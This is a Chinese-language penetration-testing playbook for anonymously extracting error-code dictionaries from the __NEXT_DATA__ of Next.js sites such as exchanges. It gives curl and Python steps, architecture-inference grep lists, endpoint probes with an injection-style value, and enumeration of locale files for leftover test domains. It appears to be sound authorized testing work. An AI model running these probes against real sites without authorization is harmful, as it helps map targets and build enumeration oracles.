# Next.js __NEXT_DATA__ 全量业务错误码字典匿名泄露（可复现手册）

## 0. 结论与适用范围

- 适用：Next.js（pages router，非 App Router）构建的交易所 / 白标站 / SaaS 控制台，页面在 SSR 时把 i18n messages 塞进
  `<script id="__NEXT_DATA__" type="application/json">` 的 `props.pageProps.messages`。
- 前提：**零账号、零 Cookie、零鉴权**；只要登录页/注册页/404 页等公开页可达。
- 收益：一张几百~上千条的「业务错误码 → 人话文案」字典 + 后端组件命名清单，直接作为后续 /mapi 探测的语义判据。
- 定级：low（信息泄露，无直接数据读取）。若码表里夹带账号状态/风控语义，可作为爆破与枚举的 oracle 辅助，但仍不单独升危。

## 1. 最小复现（一发定性）

```bash
H='https://<HOST>'
curl -sk -A "$ARTEX_UA" "$H/login/en-US/login" -o login.html
ls -l login.html                      # 典型 100KB 上下
grep -c '__NEXT_DATA__' login.html    # 1
```

解析并统计「纯数字键」数量：

```python
import json, re, sys
html = open('login.html', encoding='utf-8', errors='replace').read()
m = re.search(r'<script id="__NEXT_DATA__" type="application/json">(.*?)</script>', html, re.S)
data = json.loads(m.group(1))
msgs = data['props']['pageProps']['messages']
codes = {k: v for k, v in msgs.items() if re.fullmatch(r'\d{6,9}', str(k))}
print(len(msgs), len(codes))          # 例：1801 总文案 / 1412 数字业务码
for k in list(codes)[:5]: print(k, codes[k])
```

判据（三条同时成立才算命中）：
1. 纯数字键数量 ≥ 300（本次实测 1412 条，取值范围 130001~400100010）；
2. 文案是完整句子而非 `key` 本身（如 `Database Error`、`Verification code error`）；
3. 文案里出现后端内部命名（见 §3 的 grep 清单）。

阴性判据：只拿到几十条 UI 文案（`Login`、`Submit`）/ `messages` 不存在 / 需要带 Cookie 才有全量 ⇒ 本结论不成立，收手。

## 2. 多语言交叉确认（证明是同一张表）

```bash
curl -sk -A "$ARTEX_UA" "$H/login/zh-CN/login" -o login_zh.html
```

同一批 code 应拿到译文（`20000135: Verification code error → 验证码错误`）。
若某语言返回的 code 集合是子集，说明存在按 locale 分包，以英文页为全集基线再对比。

## 3. 码表里值得 grep 的东西（内部实现情报）

```bash
python3 - <<'PY'
import json,re
html=open('login.html',encoding='utf-8',errors='replace').read()
m=re.search(r'<script id="__NEXT_DATA__" type="application/json">(.*?)</script>',html,re.S)
msgs=json.loads(m.group(1))['props']['pageProps']['messages']
pat=re.compile(r'(Grpc|S3|Broker|Kafka|Redis|MySQL|Database|Shard|BBook|Cone|Masq|Bgw|Trace|Cipher|Internal Error|Timeout)',re.I)
for k,v in msgs.items():
    if pat.search(str(v)): print(k,'\t',v)
PY
```

实测命中的命名族（同类站点可直接套词表）：
`Broker Server Internal Error` / `Grpc Service Invoke Timeout|Error` / `Load Data From S3 Error` /
`Cone Channel Error`（撮合引擎代号）/ `AES Cipher Error` / `ERRFailedBgwTraceID` / `ErrFailedMasqClient` /
`BBookShardIsEmpty` / `DealerIdNotInBBookShard` / `Database Error`。

用途：
- 反推架构（网关/Broker、gRPC 微服务、对象存储、撮合分片、BGW 网关、Masq 客户端）；
- 后续打 /mapi 时按 code 精确判读失败分支（验证码错 / 频控 / 账号状态 / 内部超时），避免把「内部错误」误判成「参数不对」。

## 4. 附带信号 A：后端参数解析错误原样回显（差分 oracle，非注入）

```bash
# 超范围整数（Go strconv 原文回显）
curl -sk -A "$ARTEX_UA" "$H/mapi/trade/public/v1/market/kline-list?symbol=BTCUSDT&resolution=1&from=99999999999999999999&to=2"
# → {"code":14110001,"message":"strconv.ParseInt: parsing \"99999999999999999999\": value out of range", ...}

# 注入样载荷 → 被 ParseInt 拒绝，且回显原样字节
curl -sk -A "$ARTEX_UA" "$H/mapi/trade/public/v1/market/kline-list?symbol=BTCUSDT&resolution=1&from=1'--&to=2"
# → {"code":14110001,"message":"strconv.ParseInt: parsing \"1'--\": invalid syntax", ...}

# 阴性对照（合法值）→ code 0
curl -sk -A "$ARTEX_UA" "$H/mapi/trade/public/v1/market/kline-list?symbol=BTCUSDT&resolution=1&from=1&to=2"
```

判读：
- 报文暴露后端语言与解析组件（Go `strconv`）、统一错误信封（`{code,message,time}`）和错误处理路径；
- 输入被原样回显 ⇒ 可当**输入反射/日志注入探测**的差分 oracle（看 WAF、日志平台如何处理 `<script>`、换行）；
- **不是注入**：单引号/注释/`SLEEP()` 一律在 ParseInt 处被拒；须做耗时对照（本例 0.41s vs 0.28s 无分叉）再下结论，别拿 error 文本当 SQLi 证据。

## 5. 附带信号 B：数组/对象型参数触发统一兜底码

```bash
curl -sk -A "$ARTEX_UA" "$H/mapi/commom-public/index/public/v1/get-banner-detail?code[]=1"
# → {"data":null,"code":33209997,"message":"system error:0"}
```

含义：参数类型与签名不符时落到统一 `system error` 兜底分支（错误码本身也在 §1 的字典里）。
可作为「该端点存在 + 参数名正确」的轻量存在性判据，但别据此判断注入。

## 6. 附带信号 C：静态 i18n 目录残留前身品牌 / 测试域名

```bash
for f in login home register common footer invite earn; do
  curl -sk -o /tmp/$f.json -w "$f %{http_code} %{size_download}\n" "$H/static/locale/en-US/$f.json"
done
grep -rEo '(https?://[a-z0-9.-]+)' /tmp/{login,home,register,common,footer,invite,earn}.json | sort -u
```

常见残留：前身/白标品牌名（title、welcome 文案）、旧运营域（terms/ privacy 链接）、
非生产分支的下载页兜底域名（如 `https://www.test.<oldbrand>.com/{locale}/downloadApp`，来自前端 chunk 里的三元表达式）。
**测试环境域名只在授权范围内访问**，超范围仅记录不请求。

## 7. 失败/假阴性的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| `__NEXT_DATA__` 里没有 messages | App Router（RSC）构建，文案随 JS chunk 下发 | 改抓 `/_next/static/chunks/*.js` 或 `/_next/data/<buildId>/*.json` |
| 只有几十条文案 | 站点按页分包 i18n | 逐页抓（login/register/resetPwd/home/404）取并集 |
| 200 但是 CDN 挑战页/空体 | 走了本机代理或 UA 被拦 | `--noproxy '*'`，带真实浏览器 UA，必要时 `--resolve` 钉源站 |
| 需要 Cookie 才有全量 | 裁剪版（少见） | 本结论不成立；记录为「匿名仅裁剪」 |
| 码表全是 `key: key` | 未做翻译填充 | 只能当键名清单，价值降级为字段/枚举命名泄露 |

## 8. 产物

落盘建议：`codes_full.tsv`（code / EN / 当前 locale 三列，便于 diff 版本）、`errorcode_db.md`（按前缀分域：网关/Broker、会员、验证码、订单、仓位、钱包/链、活动）。